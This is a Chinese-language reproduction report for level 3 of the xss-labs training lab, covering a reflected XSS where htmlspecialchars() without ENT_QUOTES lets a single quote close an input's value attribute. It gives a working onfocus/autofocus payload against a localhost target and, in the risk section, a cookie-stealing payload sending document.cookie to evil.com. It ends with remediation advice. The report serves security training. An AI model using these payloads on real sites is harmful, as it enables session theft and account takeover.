# xss-labs-3 单引号闭合 + 事件注入 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 反射型 XSS —— 单引号闭合属性 + 事件注入 |
| 风险等级 | 高危（可窃取 Cookie、钓鱼等） |
| 影响范围 | 使用 `htmlspecialchars()` 但未加 `ENT_QUOTES` 标志的输出场景 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **攻击机**：本机（浏览器）
- **辅助工具**：开发者工具（查看源码）

## 3. 漏洞原理分析

Level 3 的回显有两处：

- `<h2>` 标签内使用了 `htmlspecialchars($str)`（安全）
- `<input name="keyword" value="">` 中也使用了 `htmlspecialchars($str)`，但默认不加 `ENT_QUOTES` 时不会转义单引号 `'`

因此，当 value 属性使用单引号包裹时，攻击者可以用 `'` 闭合 value，注入 `onfocus` 事件，配合 `autofocus` 属性实现自动触发。

## 4. 复现步骤

### 4.1 构建 Payload

```text
?keyword='onfocus='alert(1)' autofocus='
```

### 4.2 发送请求

直接在浏览器地址栏输入：

```text
http://127.0.0.1:84/xss-labs/level3.php?keyword=' onfocus='alert(1)' autofocus='
```

页面加载后，输入框自动获得焦点，触发 `onfocus` 事件，弹出 1。

### 4.3 验证原理

右键查看页面源代码，找到 `<input>` 标签，其 value 部分应显示为：

```html
<input name=keyword value=''onfocus='alert(1)' autofocus=''>
```

浏览器解析时，第一个 `'` 闭合了原 value 的开始引号，`onfocus` 成为合法属性，`autofocus` 使输入框自动聚焦，事件立即触发。

## 5. 风险分析

- 攻击者可以诱使用户点击链接，无需交互即可触发 XSS（通过 `autofocus` 自动聚焦）
- 可进一步构造窃取 Cookie 的 payload：

```text
' onfocus='document.location="http://evil.com/?c="+document.cookie' autofocus='
```

## 6. 修复建议

- 使用 `htmlspecialchars($str, ENT_QUOTES)` 同时转义单引号和双引号
- 或者统一使用双引号包裹属性值，并确保转义双引号
- 对于不需要用户输入的表单项，考虑使用 `strip_tags()` 或白名单过滤

## 7. 参考资料

- xss-labs 源码（`level3.php`）
- PHP `htmlspecialchars()` 函数文档
- OWASP XSS Prevention Cheat Sheet
